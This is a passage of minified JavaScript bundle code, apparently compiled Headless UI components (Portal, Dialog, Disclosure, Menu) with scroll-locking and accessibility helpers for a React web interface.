    r = Jn(e),
    [l, a] = p.useState(() => {
      if ((!t && n !== null) || wt.isServer) return null;
      let o = r == null ? void 0 : r.getElementById("headlessui-portal-root");
      if (o) return o;
      if (r === null) return null;
      let i = r.createElement("div");
      return (
        i.setAttribute("id", "headlessui-portal-root"), r.body.appendChild(i)
      );
    });
  return (
    p.useEffect(() => {
      l !== null &&
        ((r != null && r.body.contains(l)) ||
          r == null ||
          r.body.appendChild(l));
    }, [l, r]),
    p.useEffect(() => {
      t || (n !== null && a(n.current));
    }, [n, a, t]),
    l
  );
}
let C1 = p.Fragment;
function P1(e, t) {
  let n = e,
    r = p.useRef(null),
    l = q(
      nf((d) => {
        r.current = d;
      }),
      t
    ),
    a = Jn(r),
    o = N1(r),
    [i] = p.useState(() => {
      var d;
      return wt.isServer
        ? null
        : (d = a == null ? void 0 : a.createElement("div")) != null
        ? d
        : null;
    }),
    s = p.useContext(ni),
    u = Xn();
  return (
    te(() => {
      !o ||
        !i ||
        o.contains(i) ||
        (i.setAttribute("data-headlessui-portal", ""), o.appendChild(i));
    }, [o, i]),
    te(() => {
      if (i && s) return s.register(i);
    }, [s, i]),
    of(() => {
      var d;
      !o ||
        !i ||
        (i instanceof Node && o.contains(i) && o.removeChild(i),
        o.childNodes.length <= 0 &&
          ((d = o.parentElement) == null || d.removeChild(o)));
    }),
    u
      ? !o || !i
        ? null
        : Gd.createPortal(
            G({
              ourProps: { ref: l },
              theirProps: n,
              defaultTag: C1,
              name: "Portal",
            }),
            i
          )
      : null
  );
}
let T1 = p.Fragment,
  ff = p.createContext(null);
function L1(e, t) {
  let { target: n, ...r } = e,
    l = { ref: q(t) };
  return $.createElement(
    ff.Provider,
    { value: n },
    G({ ourProps: l, theirProps: r, defaultTag: T1, name: "Popover.Group" })
  );
}
let ni = p.createContext(null);
function j1() {
  let e = p.useContext(ni),
    t = p.useRef([]),
    n = _((a) => (t.current.push(a), e && e.register(a), () => r(a))),
    r = _((a) => {
      let o = t.current.indexOf(a);
      o !== -1 && t.current.splice(o, 1), e && e.unregister(a);
    }),
    l = p.useMemo(
      () => ({ register: n, unregister: r, portals: t }),
      [n, r, t]
    );
  return [
    t,
    p.useMemo(
      () =>
        function ({ children: a }) {
          return $.createElement(ni.Provider, { value: l }, a);
        },
      [l]
    ),
  ];
}
let $1 = K(P1),
  _1 = K(L1),
  ri = Object.assign($1, { Group: _1 });
function F1(e, t) {
  return (e === t && (e !== 0 || 1 / e === 1 / t)) || (e !== e && t !== t);
}
const R1 = typeof Object.is == "function" ? Object.is : F1,
  { useState: I1, useEffect: M1, useLayoutEffect: D1, useDebugValue: O1 } = Nr;
function z1(e, t, n) {
  const r = t(),
    [{ inst: l }, a] = I1({ inst: { value: r, getSnapshot: t } });
  return (
    D1(() => {
      (l.value = r), (l.getSnapshot = t), eo(l) && a({ inst: l });
    }, [e, r, t]),
    M1(
      () => (
        eo(l) && a({ inst: l }),
        e(() => {
          eo(l) && a({ inst: l });
        })
      ),
      [e]
    ),
    O1(r),
    r
  );
}
function eo(e) {
  const t = e.getSnapshot,
    n = e.value;
  try {
    const r = t();
    return !R1(n, r);
  } catch {
    return !0;
  }
}
function A1(e, t, n) {
  return t();
}
const W1 =
    typeof window < "u" &&
    typeof window.document < "u" &&
    typeof window.document.createElement < "u",
  U1 = !W1,
  B1 = U1 ? A1 : z1,
  H1 = "useSyncExternalStore" in Nr ? ((e) => e.useSyncExternalStore)(Nr) : B1;
function V1(e) {
  return H1(e.subscribe, e.getSnapshot, e.getSnapshot);
}
function Q1(e, t) {
  let n = e(),
    r = new Set();
  return {
    getSnapshot() {
      return n;
    },
    subscribe(l) {
      return r.add(l), () => r.delete(l);
    },
    dispatch(l, ...a) {
      let o = t[l].call(n, ...a);
      o && ((n = o), r.forEach((i) => i()));
    },
  };
}
function K1() {
  let e;
  return {
    before({ doc: t }) {
      var n;
      let r = t.documentElement;
      e = ((n = t.defaultView) != null ? n : window).innerWidth - r.clientWidth;
    },
    after({ doc: t, d: n }) {
      let r = t.documentElement,
        l = r.clientWidth - r.offsetWidth,
        a = e - l;
      n.style(r, "paddingRight", `${a}px`);
    },
  };
}
function Y1() {
  return Jd()
    ? {
        before({ doc: e, d: t, meta: n }) {
          function r(l) {
            return n.containers.flatMap((a) => a()).some((a) => a.contains(l));
          }
          t.microTask(() => {
            var l;
            if (
              window.getComputedStyle(e.documentElement).scrollBehavior !==
              "auto"
            ) {
              let i = at();
              i.style(e.documentElement, "scrollBehavior", "auto"),
                t.add(() => t.microTask(() => i.dispose()));
            }
            let a = (l = window.scrollY) != null ? l : window.pageYOffset,
              o = null;
            t.addEventListener(
              e,
              "click",
              (i) => {
                if (i.target instanceof HTMLElement)
                  try {
                    let s = i.target.closest("a");
                    if (!s) return;
                    let { hash: u } = new URL(s.href),
                      d = e.querySelector(u);
                    d && !r(d) && (o = d);
                  } catch {}
              },
              !0
            ),
              t.addEventListener(e, "touchstart", (i) => {
                if (i.target instanceof HTMLElement)
                  if (r(i.target)) {
                    let s = i.target;
                    for (; s.parentElement && r(s.parentElement); )
                      s = s.parentElement;
                    t.style(s, "overscrollBehavior", "contain");
                  } else t.style(i.target, "touchAction", "none");
              }),
              t.addEventListener(
                e,
                "touchmove",
                (i) => {
                  if (i.target instanceof HTMLElement)
                    if (r(i.target)) {
                      let s = i.target;
                      for (
                        ;
                        s.parentElement &&
                        s.dataset.headlessuiPortal !== "" &&
                        !(
                          s.scrollHeight > s.clientHeight ||
                          s.scrollWidth > s.clientWidth
                        );

                      )
                        s = s.parentElement;
                      s.dataset.headlessuiPortal === "" && i.preventDefault();
                    } else i.preventDefault();
                },
                { passive: !1 }
              ),
              t.add(() => {
                var i;
                let s = (i = window.scrollY) != null ? i : window.pageYOffset;
                a !== s && window.scrollTo(0, a),
                  o &&
                    o.isConnected &&
                    (o.scrollIntoView({ block: "nearest" }), (o = null));
              });
          });
        },
      }
    : {};
}
function G1() {
  return {
    before({ doc: e, d: t }) {
      t.style(e.documentElement, "overflow", "hidden");
    },
  };
}
function X1(e) {
  let t = {};
  for (let n of e) Object.assign(t, n(t));
  return t;
}
let an = Q1(() => new Map(), {
  PUSH(e, t) {
    var n;
    let r =
      (n = this.get(e)) != null
        ? n
        : { doc: e, count: 0, d: at(), meta: new Set() };
    return r.count++, r.meta.add(t), this.set(e, r), this;
  },
  POP(e, t) {
    let n = this.get(e);
    return n && (n.count--, n.meta.delete(t)), this;
  },
  SCROLL_PREVENT({ doc: e, d: t, meta: n }) {
    let r = { doc: e, d: t, meta: X1(n) },
      l = [Y1(), K1(), G1()];
    l.forEach(({ before: a }) => (a == null ? void 0 : a(r))),
      l.forEach(({ after: a }) => (a == null ? void 0 : a(r)));
  },
  SCROLL_ALLOW({ d: e }) {
    e.dispose();
  },
  TEARDOWN({ doc: e }) {
    this.delete(e);
  },
});
an.subscribe(() => {
  let e = an.getSnapshot(),
    t = new Map();
  for (let [n] of e) t.set(n, n.documentElement.style.overflow);
  for (let n of e.values()) {
    let r = t.get(n.doc) === "hidden",
      l = n.count !== 0;
    ((l && !r) || (!l && r)) &&
      an.dispatch(n.count > 0 ? "SCROLL_PREVENT" : "SCROLL_ALLOW", n),
      n.count === 0 && an.dispatch("TEARDOWN", n);
  }
});
function Z1(e, t, n) {
  let r = V1(an),
    l = e ? r.get(e) : void 0,
    a = l ? l.count > 0 : !1;
  return (
    te(() => {
      if (!(!e || !t))
        return an.dispatch("PUSH", e, n), () => an.dispatch("POP", e, n);
    }, [t, e]),
    a
  );
}
let to = new Map(),
  ur = new Map();
function $u(e, t = !0) {
  te(() => {
    var n;
    if (!t) return;
    let r = typeof e == "function" ? e() : e.current;
    if (!r) return;
    function l() {
      var o;
      if (!r) return;
      let i = (o = ur.get(r)) != null ? o : 1;
      if ((i === 1 ? ur.delete(r) : ur.set(r, i - 1), i !== 1)) return;
      let s = to.get(r);
      s &&
        (s["aria-hidden"] === null
          ? r.removeAttribute("aria-hidden")
          : r.setAttribute("aria-hidden", s["aria-hidden"]),
        (r.inert = s.inert),
        to.delete(r));
    }
    let a = (n = ur.get(r)) != null ? n : 0;
    return (
      ur.set(r, a + 1),
      a !== 0 ||
        (to.set(r, {
          "aria-hidden": r.getAttribute("aria-hidden"),
          inert: r.inert,
        }),
        r.setAttribute("aria-hidden", "true"),
        (r.inert = !0)),
      l
    );
  }, [e, t]);
}
function J1({
  defaultContainers: e = [],
  portals: t,
  mainTreeNodeRef: n,
} = {}) {
  var r;
  let l = p.useRef((r = n == null ? void 0 : n.current) != null ? r : null),
    a = Jn(l),
    o = _(() => {
      var i, s, u;
      let d = [];
      for (let v of e)
        v !== null &&
          (v instanceof HTMLElement
            ? d.push(v)
            : "current" in v &&
              v.current instanceof HTMLElement &&
              d.push(v.current));
      if (t != null && t.current) for (let v of t.current) d.push(v);
      for (let v of (i =
        a == null ? void 0 : a.querySelectorAll("html > *, body > *")) != null
        ? i
        : [])
        v !== document.body &&
          v !== document.head &&
          v instanceof HTMLElement &&
          v.id !== "headlessui-portal-root" &&
          (v.contains(l.current) ||
            v.contains(
              (u = (s = l.current) == null ? void 0 : s.getRootNode()) == null
                ? void 0
                : u.host
            ) ||
            d.some((g) => v.contains(g)) ||
            d.push(v));
      return d;
    });
  return {
    resolveContainers: o,
    contains: _((i) => o().some((s) => s.contains(i))),
    mainTreeNodeRef: l,
    MainTreeNode: p.useMemo(
      () =>
        function () {
          return n != null
            ? null
            : $.createElement(Hr, { features: Br.Hidden, ref: l });
        },
      [l, n]
    ),
  };
}
let ss = p.createContext(() => {});
ss.displayName = "StackContext";
var li = ((e) => ((e[(e.Add = 0)] = "Add"), (e[(e.Remove = 1)] = "Remove"), e))(
  li || {}
);
function q1() {
  return p.useContext(ss);
}
function e0({ children: e, onUpdate: t, type: n, element: r, enabled: l }) {
  let a = q1(),
    o = _((...i) => {
      t == null || t(...i), a(...i);
    });
  return (
    te(() => {
      let i = l === void 0 || l === !0;
      return (
        i && o(0, n, r),
        () => {
          i && o(1, n, r);
        }
      );
    }, [o, n, r, l]),
    $.createElement(ss.Provider, { value: o }, e)
  );
}
let pf = p.createContext(null);
function mf() {
  let e = p.useContext(pf);
  if (e === null) {
    let t = new Error(
      "You used a <Description /> component, but it is not inside a relevant parent."
    );
    throw (Error.captureStackTrace && Error.captureStackTrace(t, mf), t);
  }
  return e;
}
function t0() {
  let [e, t] = p.useState([]);
  return [
    e.length > 0 ? e.join(" ") : void 0,
    p.useMemo(
      () =>
        function (n) {
          let r = _(
              (a) => (
                t((o) => [...o, a]),
                () =>
                  t((o) => {
                    let i = o.slice(),
                      s = i.indexOf(a);
                    return s !== -1 && i.splice(s, 1), i;
                  })
              )
            ),
            l = p.useMemo(
              () => ({
                register: r,
                slot: n.slot,
                name: n.name,
                props: n.props,
              }),
              [r, n.slot, n.name, n.props]
            );
          return $.createElement(pf.Provider, { value: l }, n.children);
        },
      [t]
    ),
  ];
}
let n0 = "p";
function r0(e, t) {
  let n = Oe(),
    { id: r = `headlessui-description-${n}`, ...l } = e,
    a = mf(),
    o = q(t);
  te(() => a.register(r), [r, a.register]);
  let i = { ref: o, ...a.props, id: r };
  return G({
    ourProps: i,
    theirProps: l,
    slot: a.slot || {},
    defaultTag: n0,
    name: a.name || "Description",
  });
}
let l0 = K(r0),
  a0 = Object.assign(l0, {});
var o0 = ((e) => (
    (e[(e.Open = 0)] = "Open"), (e[(e.Closed = 1)] = "Closed"), e
  ))(o0 || {}),
  i0 = ((e) => ((e[(e.SetTitleId = 0)] = "SetTitleId"), e))(i0 || {});
let s0 = {
    0(e, t) {
      return e.titleId === t.id ? e : { ...e, titleId: t.id };
    },
  },
  la = p.createContext(null);
la.displayName = "DialogContext";
function qr(e) {
  let t = p.useContext(la);
  if (t === null) {
    let n = new Error(`<${e} /> is missing a parent <Dialog /> component.`);
    throw (Error.captureStackTrace && Error.captureStackTrace(n, qr), n);
  }
  return t;
}
function u0(e, t, n = () => [document.body]) {
  Z1(e, t, (r) => {
    var l;
    return { containers: [...((l = r.containers) != null ? l : []), n] };
  });
}
function c0(e, t) {
  return H(t.type, s0, e, t);
}
let d0 = "div",
  f0 = dt.RenderStrategy | dt.Static;
function p0(e, t) {
  let n = Oe(),
    {
      id: r = `headlessui-dialog-${n}`,
      open: l,
      onClose: a,
      initialFocus: o,
      role: i = "dialog",
      __demoMode: s = !1,
      ...u
    } = e,
    [d, v] = p.useState(0),
    g = p.useRef(!1);
  i = (function () {
    return i === "dialog" || i === "alertdialog"
      ? i
      : (g.current ||
          ((g.current = !0),
          console.warn(
            `Invalid role [${i}] passed to <Dialog />. Only \`dialog\` and and \`alertdialog\` are supported. Using \`dialog\` instead.`
          )),
        "dialog");
  })();
  let y = Jr();
  l === void 0 && y !== null && (l = (y & re.Open) === re.Open);
  let w = p.useRef(null),
    x = q(w, t),
    k = Jn(w),
    m = e.hasOwnProperty("open") || y !== null,
    c = e.hasOwnProperty("onClose");
  if (!m && !c)
    throw new Error(
      "You have to provide an `open` and an `onClose` prop to the `Dialog` component."
    );
  if (!m)
    throw new Error(
      "You provided an `onClose` prop to the `Dialog`, but forgot an `open` prop."
    );
  if (!c)
    throw new Error(
      "You provided an `open` prop to the `Dialog`, but forgot an `onClose` prop."
    );
  if (typeof l != "boolean")
    throw new Error(
      `You provided an \`open\` prop to the \`Dialog\`, but the value is not a boolean. Received: ${l}`
    );
  if (typeof a != "function")
    throw new Error(
      `You provided an \`onClose\` prop to the \`Dialog\`, but the value is not a function. Received: ${a}`
    );
  let h = l ? 0 : 1,
    [b, S] = p.useReducer(c0, {
      titleId: null,
      descriptionId: null,
      panelRef: p.createRef(),
    }),
    N = _(() => a(!1)),
    P = _((le) => S({ type: 0, id: le })),
    C = Xn() ? (s ? !1 : h === 0) : !1,
    I = d > 1,
    T = p.useContext(la) !== null,
    [A, fe] = j1(),
    je = {
      get current() {
        var le;
        return (le = b.panelRef.current) != null ? le : w.current;
      },
    },
    {
      resolveContainers: Ke,
      mainTreeNodeRef: Ye,
      MainTreeNode: Gt,
    } = J1({ portals: A, defaultContainers: [je] }),
    Ge = I ? "parent" : "leaf",
    L = y !== null ? (y & re.Closing) === re.Closing : !1,
    F = T || L ? !1 : C,
    R = p.useCallback(() => {
      var le, pt;
      return (pt = Array.from(
        (le = k == null ? void 0 : k.querySelectorAll("body > *")) != null
          ? le
          : []
      ).find((ze) =>
        ze.id === "headlessui-portal-root"
          ? !1
          : ze.contains(Ye.current) && ze instanceof HTMLElement
      )) != null
        ? pt
        : null;
    }, [Ye]);
  $u(R, F);
  let W = I ? !0 : C,
    U = p.useCallback(() => {
      var le, pt;
      return (pt = Array.from(
        (le =
          k == null
            ? void 0
            : k.querySelectorAll("[data-headlessui-portal]")) != null
          ? le
          : []
      ).find((ze) => ze.contains(Ye.current) && ze instanceof HTMLElement)) !=
        null
        ? pt
        : null;
    }, [Ye]);
  $u(U, W), ef(Ke, N, !(!C || I));
  let ue = !(I || h !== 0);
  af(k == null ? void 0 : k.defaultView, "keydown", (le) => {
    ue &&
      (le.defaultPrevented ||
        (le.key === D.Escape &&
          (le.preventDefault(), le.stopPropagation(), N())));
  }),
    u0(k, !(L || h !== 0 || T), Ke),
    p.useEffect(() => {
      if (h !== 0 || !w.current) return;
      let le = new ResizeObserver((pt) => {
        for (let ze of pt) {
          let tl = ze.target.getBoundingClientRect();
          tl.x === 0 && tl.y === 0 && tl.width === 0 && tl.height === 0 && N();
        }
      });
      return le.observe(w.current), () => le.disconnect();
    }, [h, w, N]);
  let [ft, gn] = t0(),
    bf = p.useMemo(
      () => [{ dialogState: h, close: N, setTitleId: P }, b],
      [h, b, N, P]
    ),
    gs = p.useMemo(() => ({ open: h === 0 }), [h]),
    kf = {
      ref: x,
      id: r,
      role: i,
      "aria-modal": h === 0 ? !0 : void 0,
      "aria-labelledby": b.titleId,
      "aria-describedby": ft,
    };
  return $.createElement(
    e0,
    {
      type: "Dialog",
      enabled: h === 0,
      element: w,
      onUpdate: _((le, pt) => {
        pt === "Dialog" &&
          H(le, {
            [li.Add]: () => v((ze) => ze + 1),
            [li.Remove]: () => v((ze) => ze - 1),
          });
      }),
    },
    $.createElement(
      ti,
      { force: !0 },
      $.createElement(
        ri,
        null,
        $.createElement(
          la.Provider,
          { value: bf },
          $.createElement(
            ri.Group,
            { target: w },
            $.createElement(
              ti,
              { force: !1 },
              $.createElement(
                gn,
                { slot: gs, name: "Dialog.Description" },
                $.createElement(
                  sr,
                  {
                    initialFocus: o,
                    containers: Ke,
                    features: C
                      ? H(Ge, {
                          parent: sr.features.RestoreFocus,
                          leaf: sr.features.All & ~sr.features.FocusLock,
                        })
                      : sr.features.None,
                  },
                  $.createElement(
                    fe,
                    null,
                    G({
                      ourProps: kf,
                      theirProps: u,
                      slot: gs,
                      defaultTag: d0,
                      features: f0,
                      visible: h === 0,
                      name: "Dialog",
                    })
                  )
                )
              )
            )
          )
        )
      )
    ),
    $.createElement(Gt, null)
  );
}
let m0 = "div";
function h0(e, t) {
  let n = Oe(),
    { id: r = `headlessui-dialog-overlay-${n}`, ...l } = e,
    [{ dialogState: a, close: o }] = qr("Dialog.Overlay"),
    i = q(t),
    s = _((d) => {
      if (d.target === d.currentTarget) {
        if (is(d.currentTarget)) return d.preventDefault();
        d.preventDefault(), d.stopPropagation(), o();
      }
    }),
    u = p.useMemo(() => ({ open: a === 0 }), [a]);
  return G({
    ourProps: { ref: i, id: r, "aria-hidden": !0, onClick: s },
    theirProps: l,
    slot: u,
    defaultTag: m0,
    name: "Dialog.Overlay",
  });
}
let v0 = "div";
function g0(e, t) {
  let n = Oe(),
    { id: r = `headlessui-dialog-backdrop-${n}`, ...l } = e,
    [{ dialogState: a }, o] = qr("Dialog.Backdrop"),
    i = q(t);
  p.useEffect(() => {
    if (o.panelRef.current === null)
      throw new Error(
        "A <Dialog.Backdrop /> component is being used, but a <Dialog.Panel /> component is missing."
      );
  }, [o.panelRef]);
  let s = p.useMemo(() => ({ open: a === 0 }), [a]);
  return $.createElement(
    ti,
    { force: !0 },
    $.createElement(
      ri,
      null,
      G({
        ourProps: { ref: i, id: r, "aria-hidden": !0 },
        theirProps: l,
        slot: s,
        defaultTag: v0,
        name: "Dialog.Backdrop",
      })
    )
  );
}
let y0 = "div";
function w0(e, t) {
  let n = Oe(),
    { id: r = `headlessui-dialog-panel-${n}`, ...l } = e,
    [{ dialogState: a }, o] = qr("Dialog.Panel"),
    i = q(t, o.panelRef),
    s = p.useMemo(() => ({ open: a === 0 }), [a]),
    u = _((d) => {
      d.stopPropagation();
    });
  return G({
    ourProps: { ref: i, id: r, onClick: u },
    theirProps: l,
    slot: s,
    defaultTag: y0,
    name: "Dialog.Panel",
  });
}
let x0 = "h2";
function b0(e, t) {
  let n = Oe(),
    { id: r = `headlessui-dialog-title-${n}`, ...l } = e,
    [{ dialogState: a, setTitleId: o }] = qr("Dialog.Title"),
    i = q(t);
  p.useEffect(() => (o(r), () => o(null)), [r, o]);
  let s = p.useMemo(() => ({ open: a === 0 }), [a]);
  return G({
    ourProps: { ref: i, id: r },
    theirProps: l,
    slot: s,
    defaultTag: x0,
    name: "Dialog.Title",
  });
}
let k0 = K(p0),
  S0 = K(g0),
  E0 = K(w0),
  N0 = K(h0),
  C0 = K(b0),
  Re = Object.assign(k0, {
    Backdrop: S0,
    Panel: E0,
    Overlay: N0,
    Title: C0,
    Description: a0,
  });
var _u;
let P0 =
  (_u = $.startTransition) != null
    ? _u
    : function (e) {
        e();
      };
var T0 = ((e) => (
    (e[(e.Open = 0)] = "Open"), (e[(e.Closed = 1)] = "Closed"), e
  ))(T0 || {}),
  L0 = ((e) => (
    (e[(e.ToggleDisclosure = 0)] = "ToggleDisclosure"),
    (e[(e.CloseDisclosure = 1)] = "CloseDisclosure"),
    (e[(e.SetButtonId = 2)] = "SetButtonId"),
    (e[(e.SetPanelId = 3)] = "SetPanelId"),
    (e[(e.LinkPanel = 4)] = "LinkPanel"),
    (e[(e.UnlinkPanel = 5)] = "UnlinkPanel"),
    e
  ))(L0 || {});
let j0 = {
    0: (e) => ({ ...e, disclosureState: H(e.disclosureState, { 0: 1, 1: 0 }) }),
    1: (e) => (e.disclosureState === 1 ? e : { ...e, disclosureState: 1 }),
    4(e) {
      return e.linkedPanel === !0 ? e : { ...e, linkedPanel: !0 };
    },
    5(e) {
      return e.linkedPanel === !1 ? e : { ...e, linkedPanel: !1 };
    },
    2(e, t) {
      return e.buttonId === t.buttonId ? e : { ...e, buttonId: t.buttonId };
    },
    3(e, t) {
      return e.panelId === t.panelId ? e : { ...e, panelId: t.panelId };
    },
  },
  us = p.createContext(null);
us.displayName = "DisclosureContext";
function cs(e) {
  let t = p.useContext(us);
  if (t === null) {
    let n = new Error(`<${e} /> is missing a parent <Disclosure /> component.`);
    throw (Error.captureStackTrace && Error.captureStackTrace(n, cs), n);
  }
  return t;
}
let ds = p.createContext(null);
ds.displayName = "DisclosureAPIContext";
function hf(e) {
  let t = p.useContext(ds);
  if (t === null) {
    let n = new Error(`<${e} /> is missing a parent <Disclosure /> component.`);
    throw (Error.captureStackTrace && Error.captureStackTrace(n, hf), n);
  }
  return t;
}
let fs = p.createContext(null);
fs.displayName = "DisclosurePanelContext";
function $0() {
  return p.useContext(fs);
}
function _0(e, t) {
  return H(t.type, j0, e, t);
}
let F0 = p.Fragment;
function R0(e, t) {
  let { defaultOpen: n = !1, ...r } = e,
    l = p.useRef(null),
    a = q(
      t,
      nf((k) => {
        l.current = k;
      }, e.as === void 0 || e.as === p.Fragment)
    ),
    o = p.useRef(null),
    i = p.useRef(null),
    s = p.useReducer(_0, {
      disclosureState: n ? 0 : 1,
      linkedPanel: !1,
      buttonRef: i,
      panelRef: o,
      buttonId: null,
      panelId: null,
    }),
    [{ disclosureState: u, buttonId: d }, v] = s,
    g = _((k) => {
      v({ type: 1 });
      let m = Zn(l);
      if (!m || !d) return;
      let c = k
        ? k instanceof HTMLElement
          ? k
          : k.current instanceof HTMLElement
          ? k.current
          : m.getElementById(d)
        : m.getElementById(d);
      c == null || c.focus();
    }),
    y = p.useMemo(() => ({ close: g }), [g]),
    w = p.useMemo(() => ({ open: u === 0, close: g }), [u, g]),
    x = { ref: a };
  return $.createElement(
    us.Provider,
    { value: s },
    $.createElement(
      ds.Provider,
      { value: y },
      $.createElement(
        os,
        { value: H(u, { 0: re.Open, 1: re.Closed }) },
        G({
          ourProps: x,
          theirProps: r,
          slot: w,
          defaultTag: F0,
          name: "Disclosure",
        })
      )
    )
  );
}
let I0 = "button";
function M0(e, t) {
  let n = Oe(),
    { id: r = `headlessui-disclosure-button-${n}`, ...l } = e,
    [a, o] = cs("Disclosure.Button"),
    i = $0(),
    s = i === null ? !1 : i === a.panelId,
    u = p.useRef(null),
    d = q(u, t, s ? null : a.buttonRef),
    v = rf();
  p.useEffect(() => {
    if (!s)
      return (
        o({ type: 2, buttonId: r }),
        () => {
          o({ type: 2, buttonId: null });
        }
      );
  }, [r, o, s]);
  let g = _((c) => {
      var h;
      if (s) {
        if (a.disclosureState === 1) return;
        switch (c.key) {
          case D.Space:
          case D.Enter:
            c.preventDefault(),
              c.stopPropagation(),
              o({ type: 0 }),
              (h = a.buttonRef.current) == null || h.focus();
            break;
        }
      } else
        switch (c.key) {
          case D.Space:
          case D.Enter:
            c.preventDefault(), c.stopPropagation(), o({ type: 0 });
            break;
        }
    }),
    y = _((c) => {
      switch (c.key) {
        case D.Space:
          c.preventDefault();
          break;
      }
    }),
    w = _((c) => {
      var h;
      is(c.currentTarget) ||
        e.disabled ||
        (s
          ? (o({ type: 0 }), (h = a.buttonRef.current) == null || h.focus())
          : o({ type: 0 }));
    }),
    x = p.useMemo(() => ({ open: a.disclosureState === 0 }), [a]),
    k = rs(e, u),
    m = s
      ? { ref: d, type: k, onKeyDown: g, onClick: w }
      : {
          ref: d,
          id: r,
          type: k,
          "aria-expanded": a.disclosureState === 0,
          "aria-controls": a.linkedPanel ? a.panelId : void 0,
          onKeyDown: g,
          onKeyUp: y,
          onClick: w,
        };
  return G({
    mergeRefs: v,
    ourProps: m,
    theirProps: l,
    slot: x,
    defaultTag: I0,
    name: "Disclosure.Button",
  });
}
let D0 = "div",
  O0 = dt.RenderStrategy | dt.Static;
function z0(e, t) {
  let n = Oe(),
    { id: r = `headlessui-disclosure-panel-${n}`, ...l } = e,
    [a, o] = cs("Disclosure.Panel"),
    { close: i } = hf("Disclosure.Panel"),
    s = rf(),
    u = q(t, a.panelRef, (w) => {
      P0(() => o({ type: w ? 4 : 5 }));
    });
  p.useEffect(
    () => (
      o({ type: 3, panelId: r }),
      () => {
        o({ type: 3, panelId: null });
      }
    ),
    [r, o]
  );
  let d = Jr(),
    v = d !== null ? (d & re.Open) === re.Open : a.disclosureState === 0,
    g = p.useMemo(() => ({ open: a.disclosureState === 0, close: i }), [a, i]),
    y = { ref: u, id: r };
  return $.createElement(
    fs.Provider,
    { value: a.panelId },
    G({
      mergeRefs: s,
      ourProps: y,
      theirProps: l,
      slot: g,
      defaultTag: D0,
      features: O0,
      visible: v,
      name: "Disclosure.Panel",
    })
  );
}
let A0 = K(R0),
  W0 = K(M0),
  U0 = K(z0),
  no = Object.assign(A0, { Button: W0, Panel: U0 }),
  Fu =
    /([\u2700-\u27BF]|[\uE000-\uF8FF]|\uD83C[\uDC00-\uDFFF]|\uD83D[\uDC00-\uDFFF]|[\u2011-\u26FF]|\uD83E[\uDD10-\uDDFF])/g;
function Ru(e) {
  var t, n;
  let r = (t = e.innerText) != null ? t : "",
    l = e.cloneNode(!0);
  if (!(l instanceof HTMLElement)) return r;
  let a = !1;
  for (let i of l.querySelectorAll('[hidden],[aria-hidden],[role="img"]'))
    i.remove(), (a = !0);
  let o = a ? ((n = l.innerText) != null ? n : "") : r;
  return Fu.test(o) && (o = o.replace(Fu, "")), o;
}
function B0(e) {
  let t = e.getAttribute("aria-label");
  if (typeof t == "string") return t.trim();
  let n = e.getAttribute("aria-labelledby");
  if (n) {
    let r = n
      .split(" ")
      .map((l) => {
        let a = document.getElementById(l);
        if (a) {
          let o = a.getAttribute("aria-label");
          return typeof o == "string" ? o.trim() : Ru(a).trim();
        }
        return null;
      })
      .filter(Boolean);
    if (r.length > 0) return r.join(", ");
  }
  return Ru(e).trim();
}
function H0(e) {
  let t = p.useRef(""),
    n = p.useRef("");
  return _(() => {
    let r = e.current;
    if (!r) return "";
    let l = r.innerText;
    if (t.current === l) return n.current;
    let a = B0(r).trim().toLowerCase();
    return (t.current = l), (n.current = a), a;
  });
}
var V0 = ((e) => (
    (e[(e.Open = 0)] = "Open"), (e[(e.Closed = 1)] = "Closed"), e
  ))(V0 || {}),
  Q0 = ((e) => (
    (e[(e.Pointer = 0)] = "Pointer"), (e[(e.Other = 1)] = "Other"), e
  ))(Q0 || {}),
  K0 = ((e) => (
    (e[(e.OpenMenu = 0)] = "OpenMenu"),
    (e[(e.CloseMenu = 1)] = "CloseMenu"),
    (e[(e.GoToItem = 2)] = "GoToItem"),
    (e[(e.Search = 3)] = "Search"),
    (e[(e.ClearSearch = 4)] = "ClearSearch"),
    (e[(e.RegisterItem = 5)] = "RegisterItem"),
    (e[(e.UnregisterItem = 6)] = "UnregisterItem"),
    e
  ))(K0 || {});
function ro(e, t = (n) => n) {
  let n = e.activeItemIndex !== null ? e.items[e.activeItemIndex] : null,
    r = ln(t(e.items.slice()), (a) => a.dataRef.current.domRef.current),
    l = n ? r.indexOf(n) : null;
  return l === -1 && (l = null), { items: r, activeItemIndex: l };
}
let Y0 = {
    1(e) {
      return e.menuState === 1
        ? e
        : { ...e, activeItemIndex: null, menuState: 1 };
    },
    0(e) {
      return e.menuState === 0 ? e : { ...e, __demoMode: !1, menuState: 0 };
    },
    2: (e, t) => {
      var n;
      let r = ro(e),
        l = h1(t, {
          resolveItems: () => r.items,
          resolveActiveIndex: () => r.activeItemIndex,
          resolveId: (a) => a.id,
          resolveDisabled: (a) => a.dataRef.current.disabled,
        });
      return {
        ...e,
        ...r,
        searchQuery: "",
        activeItemIndex: l,
        activationTrigger: (n = t.trigger) != null ? n : 1,
      };
    },
    3: (e, t) => {
      let n = e.searchQuery !== "" ? 0 : 1,
        r = e.searchQuery + t.value.toLowerCase(),
        l = (
          e.activeItemIndex !== null
            ? e.items
                .slice(e.activeItemIndex + n)
                .concat(e.items.slice(0, e.activeItemIndex + n))
            : e.items
        ).find((o) => {
          var i;
          return (
            ((i = o.dataRef.current.textValue) == null
              ? void 0
              : i.startsWith(r)) && !o.dataRef.current.disabled
          );
        }),
        a = l ? e.items.indexOf(l) : -1;
      return a === -1 || a === e.activeItemIndex
        ? { ...e, searchQuery: r }
        : { ...e, searchQuery: r, activeItemIndex: a, activationTrigger: 1 };
    },
    4(e) {
      return e.searchQuery === ""
        ? e
        : { ...e, searchQuery: "", searchActiveItemIndex: null };
    },
    5: (e, t) => {
      let n = ro(e, (r) => [...r, { id: t.id, dataRef: t.dataRef }]);
      return { ...e, ...n };
    },
    6: (e, t) => {
      let n = ro(e, (r) => {
        let l = r.findIndex((a) => a.id === t.id);
        return l !== -1 && r.splice(l, 1), r;
      });
      return { ...e, ...n, activationTrigger: 1 };
    },
  },
  ps = p.createContext(null);
ps.displayName = "MenuContext";
function ka(e) {
  let t = p.useContext(ps);
  if (t === null) {
    let n = new Error(`<${e} /> is missing a parent <Menu /> component.`);
    throw (Error.captureStackTrace && Error.captureStackTrace(n, ka), n);
  }
  return t;
}
function G0(e, t) {
  return H(t.type, Y0, e, t);
}
let X0 = p.Fragment;
function Z0(e, t) {
  let { __demoMode: n = !1, ...r } = e,
    l = p.useReducer(G0, {
      __demoMode: n,
      menuState: n ? 0 : 1,
      buttonRef: p.createRef(),
